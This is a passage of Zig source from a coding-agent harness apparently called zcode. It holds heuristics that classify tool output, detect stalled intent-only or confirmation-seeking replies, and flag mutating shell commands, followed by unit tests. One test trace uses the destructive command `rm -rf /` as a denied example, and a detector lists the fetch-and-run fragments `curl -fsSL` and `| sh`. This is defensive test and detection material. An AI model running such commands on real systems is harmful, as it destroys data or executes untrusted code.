        containsIgnoreCase(output, "\"return_code_interpretation\":\"error\"") or
        containsIgnoreCase(output, "\"return_code_interpretation\":\"timeout\"") or
        containsIgnoreCase(output, "\"return_code_interpretation\":\"cancelled\"") or
        containsIgnoreCase(output, "\"return_code_interpretation\":\"invalid_input\"") or
        containsIgnoreCase(output, "\"return_code_interpretation\":\"not_executed\"") or
        containsIgnoreCase(output, "\"return_code_interpretation\":\"nonstandard_termination\""))
    {
        return false;
    }

    if (containsIgnoreCase(output, "\"return_code_interpretation\":\"success\"") or
        containsIgnoreCase(output, "\"return_code_interpretation\":\"no_matches_found\"") or
        containsIgnoreCase(output, "\"return_code_interpretation\":\"files_differ\"") or
        containsIgnoreCase(output, "\"return_code_interpretation\":\"condition_false\"") or
        containsIgnoreCase(output, "\"return_code_interpretation\":\"partial_success\"") or
        containsIgnoreCase(output, "\"return_code_interpretation\":\"non_error\""))
    {
        return true;
    }

    return !outputLooksLikeFailure(output);
}

fn outputLooksLikeFailure(output: []const u8) bool {
    if (outputStartsWithFailureMarker(output)) return true;
    const trimmed = std.mem.trim(u8, output, " \t\r\n");
    return containsIgnoreCase(trimmed, "[BLOCKED]") or
        containsIgnoreCase(trimmed, " failed:") or
        containsIgnoreCase(trimmed, " failed\n");
}

/// True when a tool's output OPENS with one of zcode's own failure markers.
///
/// Split out from `outputLooksLikeFailure` because the substring half of that
/// check cannot be applied to a tool whose output is other people's text: a
/// Grep that matched the line `deploy failed: timeout` in a source file, or a
/// Read of a log, is a perfectly successful call. A marker at the very start of
/// the output is a different matter -- that is the tool speaking, not its
/// subject -- so this half is safe for any tool.
fn outputStartsWithFailureMarker(output: []const u8) bool {
    const trimmed = std.mem.trim(u8, output, " \t\r\n");
    if (trimmed.len == 0) return false;

    const prefix_failures = [_][]const u8{
        "error:",
        "edit failed",
        "edit: no match",
        "multi_edit failed",
        "write failed",
        "move failed",
        "copy failed",
        "delete failed",
        "delete blocked",
        "git apply failed",
        "git add failed",
        "git commit failed",
        "gh pr create failed",
        "open_pr unavailable",
        "run_tests failed",
        "tool execution error",
        "tool call rejected",
        "blocked by ",
        "approval required",
    };
    for (prefix_failures) |prefix| {
        if (startsWithIgnoreCase(trimmed, prefix)) return true;
    }
    return false;
}

pub fn looksLikeVerificationBlockedOrExplained(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    if (trimmed.len == 0) return false;
    return containsIgnoreCase(trimmed, "unable to verify") or
        containsIgnoreCase(trimmed, "could not verify") or
        containsIgnoreCase(trimmed, "couldn't verify") or
        containsIgnoreCase(trimmed, "verification blocked") or
        containsIgnoreCase(trimmed, "verification was blocked") or
        containsIgnoreCase(trimmed, "sandbox blocked") or
        containsIgnoreCase(trimmed, "tests could not run") or
        containsIgnoreCase(trimmed, "no tests exist") or
        containsIgnoreCase(trimmed, "no automated tests") or
        containsIgnoreCase(trimmed, "test suite is unavailable") or
        containsIgnoreCase(trimmed, "FINAL_NO_ACTION");
}

pub fn looksLikeNoActionOrBlocker(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    if (trimmed.len == 0) return false;
    return containsIgnoreCase(trimmed, "FINAL_NO_ACTION") or
        containsIgnoreCase(trimmed, "no changes needed") or
        containsIgnoreCase(trimmed, "nothing to change") or
        containsIgnoreCase(trimmed, "already up to date") or
        containsIgnoreCase(trimmed, "already implemented") or
        containsIgnoreCase(trimmed, "no action needed") or
        containsIgnoreCase(trimmed, "blocked by") or
        containsIgnoreCase(trimmed, "blocked because") or
        containsIgnoreCase(trimmed, "cannot proceed") or
        containsIgnoreCase(trimmed, "can't proceed") or
        containsIgnoreCase(trimmed, "unable to proceed");
}

pub fn nonExecutionModeToolGuidance(mode: repl.SessionMode) []const u8 {
    return switch (mode) {
        .planning => "Planning mode does not execute tools. Use /plan approve to execute the plan, or switch to /mode execution.",
        .brainstorm => "Brainstorm mode does not execute tools. Switch to /mode planning to draft a plan or /mode execution to run tools.",
        .review => "Review mode uses read-only tools only. Switch to /mode execution to make changes.",
        .execution => "Switch to /mode execution to run tools.",
    };
}

pub fn shouldRequireActionAfterReadOnlyStall(prompt: []const u8) bool {
    const phrase_cues = [_][]const u8{
        "set up",
        "wire up",
        "work on",
        "make changes",
        "make the changes",
    };
    for (phrase_cues) |cue| {
        if (containsIgnoreCase(prompt, cue)) return true;
    }

    const word_cues = [_][]const u8{
        "fix",
        "implement",
        "update",
        "change",
        "configure",
        "set up",
        "setup",
        "install",
        "connect",
        "deploy",
        "provision",
        "wire up",
        "enable",
        "disable",
        "start",
        "restart",
        "launch",
        "refactor",
        "improve",
        "work on",
        "build",
        "add",
        "remove",
        "delete",
        "commit",
        "push",
        "apply",
        "write",
        "edit",
        "create",
    };
    for (word_cues) |cue| {
        if (containsWordCueIgnoreCase(prompt, cue)) return true;
    }
    return false;
}

pub fn looksLikeBareShellCommandPrompt(prompt: []const u8) bool {
    const trimmed = std.mem.trim(u8, prompt, " \t\r\n");
    if (trimmed.len == 0 or trimmed.len > 160) return false;
    if (std.mem.indexOfAny(u8, trimmed, "\r\n") != null) return false;
    if (std.mem.indexOfScalar(u8, trimmed, '?') != null) return false;

    if (containsIgnoreCase(trimmed, "please ") or
        containsIgnoreCase(trimmed, "can you ") or
        containsIgnoreCase(trimmed, "could you ") or
        containsIgnoreCase(trimmed, "what ") or
        containsIgnoreCase(trimmed, "explain "))
    {
        return false;
    }

    var first_it = std.mem.tokenizeAny(u8, trimmed, " \t");
    const first = first_it.next() orelse return false;

    const exact_commands = [_][]const u8{
        "ls",     "pwd", "date", "whoami",   "hostname",
        "uptime", "id",  "env",  "printenv", "ps",
        "df",     "du",  "top",  "htop",
    };
    for (exact_commands) |cmd| {
        if (std.ascii.eqlIgnoreCase(first, cmd)) return true;
    }

    if (std.ascii.eqlIgnoreCase(first, "go")) {
        return startsWithIgnoreCase(trimmed, "go test") or
            startsWithIgnoreCase(trimmed, "go run") or
            startsWithIgnoreCase(trimmed, "go build") or
            startsWithIgnoreCase(trimmed, "go env") or
            startsWithIgnoreCase(trimmed, "go list") or
            startsWithIgnoreCase(trimmed, "go mod") or
            startsWithIgnoreCase(trimmed, "go version");
    }

    const prefix_commands = [_][]const u8{
        "git",     "npm",  "pnpm",  "yarn",   "bun",
        "node",    "zig",  "cargo", "pytest", "python",
        "python3", "make", "cmake", "docker", "kubectl",
        "ollama",  "rg",   "grep",  "find",   "cat",
        "tail",    "head", "curl",
    };
    for (prefix_commands) |cmd| {
        if (std.ascii.eqlIgnoreCase(first, cmd)) return true;
    }

    return false;
}

pub fn shouldDirectDispatchBareShellCommandPrompt(prompt: []const u8) bool {
    if (!looksLikeBareShellCommandPrompt(prompt)) return false;

    const trimmed = std.mem.trim(u8, prompt, " \t\r\n");
    var first_it = std.mem.tokenizeAny(u8, trimmed, " \t");
    const first = first_it.next() orelse return false;

    const interactive_commands = [_][]const u8{
        "top",
        "htop",
    };
    for (interactive_commands) |cmd| {
        if (std.ascii.eqlIgnoreCase(first, cmd)) return false;
    }
    return true;
}

fn containsWordCueIgnoreCase(haystack: []const u8, needle: []const u8) bool {
    var cursor: usize = 0;
    while (findIgnoreCase(haystack, needle, cursor)) |idx| {
        const before_ok = idx == 0 or isCueBoundary(haystack[idx - 1]);
        const after_idx = idx + needle.len;
        const after_ok = after_idx >= haystack.len or isCueBoundary(haystack[after_idx]);
        if (before_ok and after_ok) return true;
        cursor = idx + 1;
        if (cursor >= haystack.len) break;
    }
    return false;
}

fn isCueBoundary(ch: u8) bool {
    return !std.ascii.isAlphanumeric(ch) and ch != '_';
}

fn looksLikeActionRequest(prompt: []const u8) bool {
    const cues = [_][]const u8{
        // Mutation verbs
        "fix",
        "implement",
        "update",
        "change",
        "configure",
        "set up",
        "setup",
        "install",
        "connect",
        "deploy",
        "provision",
        "wire up",
        "enable",
        "disable",
        "start",
        "restart",
        "launch",
        "refactor",
        "improve",
        "work on",
        "build",
        "add",
        "remove",
        "commit",
        "push",
        // Investigation / inspection verbs. Screenshot bug: a user
        // asking "Find zcode source code on my machine" was not
        // classified as an action request, so the intent-reprompt
        // loop never fired when the model emitted "I'll help you
        // find ..." without any tool_calls. The model stalled on
        // its own "Let me search for it" declaration. These cues
        // cover the read-only inspection verbs that still need a
        // tool call to actually answer.
        "analyze",
        "review",
        "investigate",
        "debug",
        "find",
        "search",
        "locate",
        "look for",
        "look up",
        "show me",
        "show the",
        "list",
        "list the",
        "list all",
        "where is",
        "where's",
        "which file",
        "which files",
        "which dir",
        "inspect",
        "explore",
        "read",
        "grep",
        "check if",
        "check whether",
        "tell me",
        "discover",
        // Interrogative openers that, inside a coding-agent workspace,
        // almost always require a tool call to answer (read a file,
        // grep the tree, git log, etc.). Without these the model was
        // accepted when it replied with pure narration like "Let me
        // explore the project structure to understand what this
        // project is about." and never actually did the exploration.
        "what is",
        "what's",
        "what does",
        "what are",
        "what do",
        "how does",
        "how do",
        "how is",
        "how are",
        "why does",
        "why is",
        "why are",
        "when does",
        "when is",
        "where does",
        "describe",
        "explain",
        "summarize",
    };

    for (cues) |cue| {
        if (containsIgnoreCase(prompt, cue)) return true;
    }
    return false;
}

fn looksLikeCompletionBlocker(text: []const u8) bool {
    return containsIgnoreCase(text, "FINAL_NO_ACTION") or
        containsIgnoreCase(text, "blocked") or
        containsIgnoreCase(text, "sandbox") or
        containsIgnoreCase(text, "failed to start") or
        containsIgnoreCase(text, "could not start");
}

fn looksLikeIntentOnlyResponse(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    if (trimmed.len == 0) return false;
    if (looksLikeCompletionReport(trimmed)) return false;
    if (looksLikeConfirmationSeekingResponse(trimmed)) return true;

    const starters = [_][]const u8{
        "i'll ",
        "i’ll ",
        "i will ",
        "let me ",
        "first, let me",
        "i can start",
        "i'll begin",
        "i’ll begin",
        "i will begin",
        "i'll start",
        "i’ll start",
        "i will start",
        "i'll now ",
        "i’ll now ",
        "i will now ",
        "i'll help ",
        "i’ll help ",
        "i will help ",
        "i can help ",
        "happy to help",
        "sure, let",
        "sure! let",
        "ok, let",
        "okay, let",
        "to do this,",
        "to accomplish this,",
        "to implement this,",
        "to fix this,",
        "to complete this,",
        "here's my plan",
        "here is my plan",
        "my plan is",
        "the approach will be",
        "i'll proceed",
        "i’ll proceed",
        "i will proceed",
        "of course,",
        "of course!",
        "absolutely,",
        "absolutely!",
        "certainly,",
        "certainly!",
        "great, let",
        "great! let",
    };
    for (starters) |starter| {
        if (startsWithIgnoreCase(trimmed, starter)) return true;
    }

    const inline_cues = [_][]const u8{
        "let me start by",
        "i will start by",
        "i'll start by",
        "i’ll start by",
        "i'll begin by",
        "i’ll begin by",
        "i will begin by",
        "let me now ",
        "i'll now ",
        "i’ll now ",
        "i will now ",
        "i am going to ",
        "i'm going to ",
        "i’m going to ",
        "i'll need to ",
        "i’ll need to ",
        "i will need to ",
        "the next step",
        "next, i'll",
        "next, i’ll",
        "next, i will",
        "then i'll",
        "then i’ll",
        "then i will",
        "first, i'll",
        "first, i’ll",
        "first, i will",
        "my approach:",
        "here's what i'll do",
        "here's what i’ll do",
        "here is what i'll do",
        "here is what i’ll do",
        "here's the plan",
        "here is the plan",
        "steps to",
        "to solve this",
        "to address this",
        "let me walk",
        "let me outline",
        "let me explain",
    };
    for (inline_cues) |cue| {
        if (containsIgnoreCase(trimmed, cue)) return true;
    }

    if (containsIgnoreCase(trimmed, "right now") or containsIgnoreCase(trimmed, "next i")) {
        const action_terms = [_][]const u8{
            "fix",
            "implement",
            "write",
            "edit",
            "update",
            "change",
            "refactor",
            "review",
            "investigate",
            "analyze",
            "search",
            "read",
            "run",
            "execute",
            "build",
            "create",
            "add",
            "remove",
        };
        for (action_terms) |term| {
            if (containsIgnoreCase(trimmed, term)) return true;
        }
    }

    return false;
}

/// True when the text has the shape of a delivered deliverable
/// (analysis, plan, summary, code block) rather than a short
/// chat-style ask. Used to gate confirmation-seeking detection
/// so a closing follow-up question at the end of a long analysis
/// doesn't look like mid-task stalling.
fn looksLikeDeliveredContent(trimmed: []const u8) bool {
    // Long responses almost always carry substantive output.
    if (trimmed.len > 400) return true;
    // Bullet / numbered / heading / fenced-code markers at line
    // start are strong "I shipped something" signals. The \n
    // anchor avoids matching dashes mid-sentence.
    if (std.mem.indexOf(u8, trimmed, "\n- ") != null) return true;
    if (std.mem.indexOf(u8, trimmed, "\n* ") != null) return true;
    if (std.mem.indexOf(u8, trimmed, "\n1. ") != null) return true;
    if (std.mem.indexOf(u8, trimmed, "\n## ") != null) return true;
    if (std.mem.indexOf(u8, trimmed, "\n# ") != null) return true;
    if (std.mem.indexOf(u8, trimmed, "```") != null) return true;
    return false;
}

fn looksLikeConfirmationSeekingResponse(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    if (trimmed.len == 0) return false;

    // End-of-turn offers ("here's the analysis -- would you like
    // me to go deeper on X?") are semantically different from a
    // mid-task blocker ("should I proceed with the refactor?").
    // When the response clearly delivered substantive content
    // (length, bullets, numbered list, code fence, headings) the
    // closing question is a follow-up menu the USER should answer,
    // not a signal for zcode to auto-continue. Without this gate
    // any Kimi-style analysis that ended with "want me to go
    // deeper?" tripped the loop detector.
    if (looksLikeDeliveredContent(trimmed)) return false;

    const direct_cues = [_][]const u8{
        "would you like me to",
        "do you want me to",
        "should i ",
        "shall i ",
        "may i ",
        "can i go ahead",
        "please confirm",
        "once you confirm",
        "after you confirm",
        "if you'd like, i can",
        "if you would like, i can",
        "let me know if you'd like",
        "let me know if you want me to",
        "tell me if you want me to",
        "if you want me to proceed",
        "if you want me to continue",
    };
    for (direct_cues) |cue| {
        if (containsIgnoreCase(trimmed, cue)) return true;
    }

    if (std.mem.endsWith(u8, trimmed, "?")) {
        // Concrete "may I go ahead with X" cues only. "can i help" was
        // previously in this list but matches the generic greeting
        // closer "How can I help you today?" and sent conversational
        // replies into the tool-call reprompt loop. Similarly, "can i
        // do" was removed because it matches inside "what can i do for
        // you today?" -- the exact fragment every chit-chat reply
        // contains. Real concrete action asks ("should i proceed?")
        // are still caught by the remaining cues.
        const question_cues = [_][]const u8{
            "should i ",
            "shall i ",
            "would you like me to",
            "do you want me to",
            "may i ",
            "can i proceed",
            "can i continue",
            "can i go",
            "can i start",
            "can i run",
            "proceed with",
            "continue with",
            "go ahead with",
        };
        for (question_cues) |cue| {
            if (containsIgnoreCase(trimmed, cue)) return true;
        }
    }

    return false;
}

pub fn looksLikeIncompleteProgressReport(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    if (trimmed.len == 0) return false;

    // Strong cues: phrases that unambiguously describe work still
    // pending, not rhetorical flourishes that happen to survive in
    // a completed summary.
    const direct_cues = [_][]const u8{
        "next i'll",
        "next i’ll",
        "next i will",
        "then i'll",
        "then i’ll",
        "then i will",
        "i'll now ",
        "i’ll now ",
        "i will now ",
        "i still need",
        "i still have to",
        "still need to",
        "still have to",
        "left to do",
        "continue with",
        "continue by",
        "before i can finish",
        "before i finish",
        "one more step",
        "another step",
        "not complete",
        "not finished",
        "first, i'll",
        "first, i’ll",
        "first i'll",
        "first i’ll",
        "now i'll",
        "now i’ll",
        "now i will",
        "here's my plan",
        "here is my plan",
        "the plan is",
        "i'm going to",
    };
    for (direct_cues) |cue| {
        if (containsIgnoreCase(trimmed, cue)) return true;
    }

    // Weak cues: forward-looking first-person phrases that ONLY
    // signal pending work when paired with a concrete action verb
    // (run / check / search / read / inspect / investigate / look /
    // explore / analyze / examine / verify / test / edit / write).
    //
    // Without this anchoring, plain phrases like "let me know if",
    // "I'll summarize", "let me explain" -- all common closers in a
    // finished analysis -- triggered the old heuristic and sent
    // zcode into a re-prompt loop after every tool-using turn.
    const weak_starters = [_][]const u8{
        "let me ",
        "let's ",
        "i'll ",
        "i’ll ",
        "i will ",
        "i need to ",
        "now let me ",
    };
    for (weak_starters) |starter| {
        var search_cursor: usize = 0;
        while (findIgnoreCase(trimmed, starter, search_cursor)) |idx| {
            const after_start = idx + starter.len;
            if (startsWithConcreteActionVerb(trimmed[after_start..])) return true;
            search_cursor = idx + 1;
            if (search_cursor >= trimmed.len) break;
        }
    }

    return false;
}

fn findIgnoreCase(hay: []const u8, needle: []const u8, start: usize) ?usize {
    if (start > hay.len) return null;
    if (needle.len == 0) return start;
    if (start + needle.len > hay.len) return null;
    var i: usize = start;
    const last = hay.len - needle.len;
    while (i <= last) : (i += 1) {
        var matches = true;
        for (needle, 0..) |n, j| {
            if (std.ascii.toLower(hay[i + j]) != std.ascii.toLower(n)) {
                matches = false;
                break;
            }
        }
        if (matches) return i;
    }
    return null;
}

fn startsWithConcreteActionVerb(rest: []const u8) bool {
    const action_verbs = [_][]const u8{
        "run ",
        "check ",
        "search ",
        "look ",
        "look into ",
        "read ",
        "inspect ",
        "investigate ",
        "explore ",
        "analyze ",
        "analyse ",
        "examine ",
        "verify ",
        "validate ",
        "test ",
        "edit ",
        "write ",
        "modify ",
        "update ",
        "refactor ",
        "fix ",
        "apply ",
        "create ",
        "add ",
        "remove ",
        "delete ",
        "call ",
        "invoke ",
        "execute ",
        "start ",
        "start by ",
        "get started ",
        "take a look ",
        "take a closer look ",
        "build ",
        "compile ",
        "grep ",
        "glob ",
        "find ",
        "install ",
        "start ",
        "spawn ",
        "kick off ",
        "fetch ",
        "download ",
        "upload ",
        "push ",
        "pull ",
        "commit ",
        "dispatch ",
        "open ",
        "probe ",
        "continue ",
    };
    for (action_verbs) |verb| {
        if (rest.len < verb.len) continue;
        var matches = true;
        for (verb, 0..) |v, j| {
            if (std.ascii.toLower(rest[j]) != std.ascii.toLower(v)) {
                matches = false;
                break;
            }
        }
        if (matches) return true;
    }
    return false;
}

fn looksLikeUnnecessaryTimeoutChoice(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    if (trimmed.len == 0) return false;

    const timeout_cues = [_][]const u8{
        "increase the timeout",
        "increase timeout",
        "try again",
        "retry the download",
        "resume the process",
        "resume the download",
        "check the status of the download",
        "check the status",
        "download is only at",
        "download is at",
        "timed out after",
    };
    var matched_timeout_cue = false;
    for (timeout_cues) |cue| {
        if (containsIgnoreCase(trimmed, cue)) {
            matched_timeout_cue = true;
            break;
        }
    }
    if (!matched_timeout_cue) return false;

    if (containsIgnoreCase(trimmed, "would you like to") or
        containsIgnoreCase(trimmed, "do you want to") or
        containsIgnoreCase(trimmed, "should i ") or
        containsIgnoreCase(trimmed, "or check the status"))
    {
        return true;
    }

    return false;
}

fn looksLikeInstructionalCommandResponse(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    if (trimmed.len == 0) return false;
    if (looksLikeCompletionReport(trimmed)) return false;

    const direct_cues = [_][]const u8{
        "you can run",
        "run this command",
        "run the following",
        "execute the following",
        "use this command",
        "replace this with",
        "on your server",
        "on the spark server",
        "ssh user@",
        "ssh ",
        "```bash",
        "```sh",
        "$ ",
    };
    for (direct_cues) |cue| {
        if (containsIgnoreCase(trimmed, cue)) return true;
    }

    var lines = std.mem.splitScalar(u8, trimmed, '\n');
    while (lines.next()) |line| {
        const l = std.mem.trim(u8, line, " \t\r");
        if (l.len == 0) continue;
        if (std.mem.startsWith(u8, l, "ssh ") or
            std.mem.startsWith(u8, l, "ollama ") or
            std.mem.startsWith(u8, l, "curl ") or
            std.mem.startsWith(u8, l, "export ") or
            std.mem.startsWith(u8, l, "sudo ") or
            std.mem.startsWith(u8, l, "docker ") or
            std.mem.startsWith(u8, l, "systemctl "))
        {
            return true;
        }
    }

    return false;
}

fn looksLikeCompletionReport(text: []const u8) bool {
    const cues = [_][]const u8{
        "here's what i changed",
        "what i changed",
        "changes made",
        "i updated",
        "i've updated",
        "i implemented",
        "i've implemented",
        "i configured",
        "i've configured",
        "configuration complete",
        "setup complete",
        "set up complete",
        "install complete",
        "installation complete",
        "successfully configured",
        "successfully installed",
        "successfully connected",
        "successfully deployed",
        "verified the setup",
        "verified the model is running",
        "verified it is running",
        "completed the task",
        "finished the task",
        "task is complete",
        "work is complete",
        "ran tests",
        "tests passed",
        "diff",
        "```diff",
        "committed",
        "pushed",
    };
    for (cues) |cue| {
        if (containsIgnoreCase(text, cue)) return true;
    }
    return false;
}

fn looksLikeVerificationCommand(command: []const u8) bool {
    return containsIgnoreCase(command, "test") or
        containsIgnoreCase(command, "check") or
        containsIgnoreCase(command, "lint") or
        containsIgnoreCase(command, "fmt --check") or
        containsIgnoreCase(command, "build") or
        containsIgnoreCase(command, "git diff") or
        containsIgnoreCase(command, "git status") or
        containsIgnoreCase(command, "git log") or
        containsIgnoreCase(command, "status") or
        containsIgnoreCase(command, "health") or
        containsIgnoreCase(command, "--version") or
        containsIgnoreCase(command, "version") or
        containsIgnoreCase(command, "show ") or
        containsIgnoreCase(command, " list") or
        startsWithIgnoreCase(command, "list ") or
        containsIgnoreCase(command, " ps") or
        startsWithIgnoreCase(command, "ps ");
}

fn looksLikeMutatingCommand(command: []const u8) bool {
    const lowered = std.mem.trim(u8, command, " \t\r\n");
    if (looksLikeVerificationCommand(lowered)) return false;
    return containsIgnoreCase(lowered, "git apply") or
        containsIgnoreCase(lowered, "git add") or
        containsIgnoreCase(lowered, "git commit") or
        containsIgnoreCase(lowered, "git push") or
        containsIgnoreCase(lowered, "mv ") or
        containsIgnoreCase(lowered, "cp ") or
        containsIgnoreCase(lowered, "rm ") or
        containsIgnoreCase(lowered, "sed -i") or
        containsIgnoreCase(lowered, "tee ") or
        containsIgnoreCase(lowered, "cat >") or
        containsIgnoreCase(lowered, "printf ") and containsIgnoreCase(lowered, " >") or
        containsIgnoreCase(lowered, "touch ") or
        containsIgnoreCase(lowered, "mkdir ") or
        containsIgnoreCase(lowered, "chmod ") or
        containsIgnoreCase(lowered, "chown ") or
        containsIgnoreCase(lowered, "install ") or
        containsIgnoreCase(lowered, "npm install") or
        containsIgnoreCase(lowered, "pnpm install") or
        containsIgnoreCase(lowered, "yarn add") or
        containsIgnoreCase(lowered, "pip install") or
        containsIgnoreCase(lowered, "uv pip install") or
        containsIgnoreCase(lowered, "cargo add") or
        containsIgnoreCase(lowered, "go get") or
        containsIgnoreCase(lowered, "curl -fsSL") or
        containsIgnoreCase(lowered, "| sh") or
        containsIgnoreCase(lowered, "systemctl start") or
        containsIgnoreCase(lowered, "systemctl restart") or
        containsIgnoreCase(lowered, "docker run") or
        containsIgnoreCase(lowered, "kubectl apply");
}

const startsWithIgnoreCase = parse_helpers.startsWithIgnoreCase;
const containsIgnoreCase = parse_helpers.containsIgnoreCase;

// --- Tests ---

const testing = std.testing;

/// One shared, empty MCP client for a test's `ToolExecContext.mcp`.
///
/// `.mcp = undefined` stood here, and it was a segfault waiting for its first
/// reader: `ToolExecContext.mcp` is not optional, and `runApprovedToolTrace`
/// hands it to the dispatch layer for EVERY tool, not only the MCP ones -- so
/// as soon as dispatch read anything off that pointer (it now looks for
/// answers to backgrounded MCP calls before each tool), every one of these
/// tests crashed on garbage. A real client is no harder: no server is
/// configured on it, so every MCP path is a no-op.
///
/// Process-lifetime on purpose, with its own allocator, so no test owns it and
/// none has to free it.
var shared_test_mcp_client: ?mcp_client.Client = null;

fn testMcpClient() *mcp_client.Client {
    if (shared_test_mcp_client == null) {
        // `Client.init` creates the registry's directory, so the path has to
        // be somewhere writable -- but nothing ever reads or writes the
        // registry itself, because no test configures a server on this client.
        const tmp = @import("core/env.zig").getenv("TMPDIR") orelse "/tmp";
        const registry = std.fmt.allocPrint(
            std.heap.page_allocator,
            "{s}/zcode-test-mcp/servers.json",
            .{std.mem.trimEnd(u8, tmp, "/")},
        ) catch @panic("could not build the shared test MCP client's path");
        defer std.heap.page_allocator.free(registry);
        shared_test_mcp_client = mcp_client.Client.init(
            std.heap.page_allocator,
            registry,
        ) catch @panic("could not build the shared test MCP client");
    }
    return &shared_test_mcp_client.?;
}

test "enterprise-ops-002: the audit args field is always a valid UTF-8 string" {
    // `truncateAuditArgs` used to cut at a fixed 4096-byte boundary, which
    // manufactures invalid UTF-8 out of a perfectly valid argument string --
    // and `std.json` serialises an invalid `[]const u8` as an array of byte
    // integers rather than a string, which defeats secret redaction and the
    // audit logger's privacy pass alike.
    const allocator = testing.allocator;

    // 4095 ASCII bytes then a 3-byte codepoint, so the cap lands on its
    // first continuation byte.
    var args = try allocator.alloc(u8, 4095 + 3);
    defer allocator.free(args);
    @memset(args[0..4095], 'a');
    @memcpy(args[4095..], "\u{2713}");

    const truncated = truncateAuditArgs(args);
    try testing.expectEqual(@as(usize, 4095), truncated.len);
    try testing.expect(std.unicode.utf8ValidateSlice(truncated));

    const audit_args = try auditArgsAlloc(allocator, args);
    defer allocator.free(audit_args);
    try testing.expect(std.unicode.utf8ValidateSlice(audit_args));

    // Already-invalid input (a shell argument carrying raw bytes) is
    // sanitised, so the serialiser still emits a JSON string.
    const invalid = "cat \xff\xfe/tmp/x";
    const sanitised = try auditArgsAlloc(allocator, invalid);
    defer allocator.free(sanitised);
    try testing.expect(std.unicode.utf8ValidateSlice(sanitised));
    const payload = try std.fmt.allocPrint(allocator, "{f}", .{std.json.fmt(.{ .args = sanitised }, .{})});
    defer allocator.free(payload);
    try testing.expect(std.mem.startsWith(u8, payload, "{\"args\":\""));
}

test "traceIsError flags refusals, non-runs and self-reported failures" {
    const shell_ok = "1c1\n[exit_code=1]\n[shell_result] " ++
        "{\"return_code_interpretation\":\"files_differ\"}\n";
    const shell_bad = "[stderr]\nNo such file or directory\n[exit_code=1]\n" ++
        "[shell_result] {\"return_code_interpretation\":\"error\"}\n";

    // A permission gate said no.
    try testing.expect(traceIsError(.{
        .name = @constCast("Bash"),
        .args = @constCast("command=\"rm -rf /\""),
        .risk = .BLOCKED,
        .approval_state = .denied,
        .executed = false,
        .duration_ms = 0,
        .output = @constCast("denied by rule"),
    }));
    // The call never ran (dispatch threw, unknown tool, invalid input).
    try testing.expect(traceIsError(.{
        .name = @constCast("Read"),
        .args = @constCast("file_path=/missing"),
        .risk = .LOW,
        .approval_state = .auto_approved,
        .executed = false,
        .duration_ms = 0,
        .output = @constCast("tool execution error: FileNotFound"),
    }));
    // It ran and reported failure in its own output.
    try testing.expect(traceIsError(.{
        .name = @constCast("Bash"),
        .args = @constCast("command=\"cat missing\""),
        .risk = .LOW,
        .approval_state = .auto_approved,
        .executed = true,
        .duration_ms = 1,
        .output = @constCast(shell_bad),
    }));
    // A documented benign exit 1 is NOT an error.
    try testing.expect(!traceIsError(.{
        .name = @constCast("Bash"),
        .args = @constCast("command=\"diff a b\""),
        .risk = .LOW,
        .approval_state = .auto_approved,
        .executed = true,
        .duration_ms = 1,
        .output = @constCast(shell_ok),
    }));
    // Finding nothing is not failing: the call did what it was asked.
    try testing.expect(!traceIsError(.{
        .name = @constCast("Grep"),
        .args = @constCast("pattern=nope"),
        .risk = .LOW,
        .approval_state = .auto_approved,
        .executed = true,
        .duration_ms = 1,
        .output = @constCast("No matches found"),
    }));
    // A read-only tool that refused its target opens its output with a marker.
    try testing.expect(traceIsError(.{
        .name = @constCast("Read"),
        .args = @constCast("file_path=/tmp/sub"),
        .risk = .LOW,
        .approval_state = .auto_approved,
        .executed = true,
        .duration_ms = 1,
        .output = @constCast("error: '/tmp/sub' is a directory, not a file."),
    }));
    // ...but a search that MATCHED somebody else's failure text has not failed.
    try testing.expect(!traceIsError(.{
        .name = @constCast("Grep"),
        .args = @constCast("pattern=failed"),
        .risk = .LOW,
        .approval_state = .auto_approved,
        .executed = true,
        .duration_ms = 1,
        .output = @constCast("deploy.log:12:  deploy failed: timeout\n"),
    }));
}

test "action narration: a promise of action still nudges" {
    try testing.expect(looksLikeBlatantActionNarration("I'll run the tests now."));
    try testing.expect(looksLikeBlatantActionNarration("Let me check the config."));
    try testing.expect(looksLikeBlatantActionNarration("I will look up the docs."));
    try testing.expect(looksLikeBlatantActionNarration("I'm going to create the file."));
}

test "action narration: announcing a stop is not a pending action" {
    // Same opener, opposite meaning: the model ended its turn on purpose, so
    // there is nothing to chase and no extra round to spend.
    try testing.expect(!looksLikeBlatantActionNarration("I will stop there."));
    try testing.expect(!looksLikeBlatantActionNarration("I'll stop here and wait for your call."));
    try testing.expect(!looksLikeBlatantActionNarration("Let me hold off until you confirm."));
    try testing.expect(!looksLikeBlatantActionNarration("I'll leave it at that."));
    try testing.expect(!looksLikeBlatantActionNarration("I will not proceed without your approval."));
}

test "action narration: a stop declaration does not reprompt for tool calls" {
    const none: model_output.ControlActions = .{};
    try testing.expect(!shouldRepromptForToolCalls("Run the shell command.", "I will stop there.", none));
    try testing.expect(shouldRepromptForToolCalls("Run the shell command.", "I'll run it now.", none));
}

test "a tool call typed into the message body reprompts for a real one" {
    const none: model_output.ControlActions = .{};
    // The live GLM stall: an exit-0 turn whose "answer" was unexecuted
    // markup. Nothing in the narration heuristics could see it, so the turn
    // ended as though the work were done.
    try testing.expect(shouldRepromptForToolCalls(
        "run the build in the background and wait for it",
        "I've started the build. I'll wait for the background task to exit using Monitor." ++
            "<tool_call>Monitor<arg_key>command</arg_key><arg_value>wait</arg_value></tool_call>",
        none,
    ));
    // It reprompts regardless of how the user phrased the request: markup in
    // the body means the model was mid-call, not finished, even when the
    // prompt reads as a question and the text has no narration opener.
    try testing.expect(shouldRepromptForToolCalls(
        "what does the config say?",
        "<tool_call>Read<arg_key>file_path</arg_key><arg_value>/w/config.toml",
        none,
    ));
    // And it is not fooled by a "stopping" phrase: the markup outranks it,
    // because a model that wrote a tool call has not ended its turn.
    try testing.expect(shouldRepromptForToolCalls(
        "run the shell command",
        "I'll stop there.<tool_call>Bash<arg_key>command</arg_key>",
        none,
    ));
}

test "an answer that merely discusses tool-call markup is a finished answer" {
    const none: model_output.ControlActions = .{};
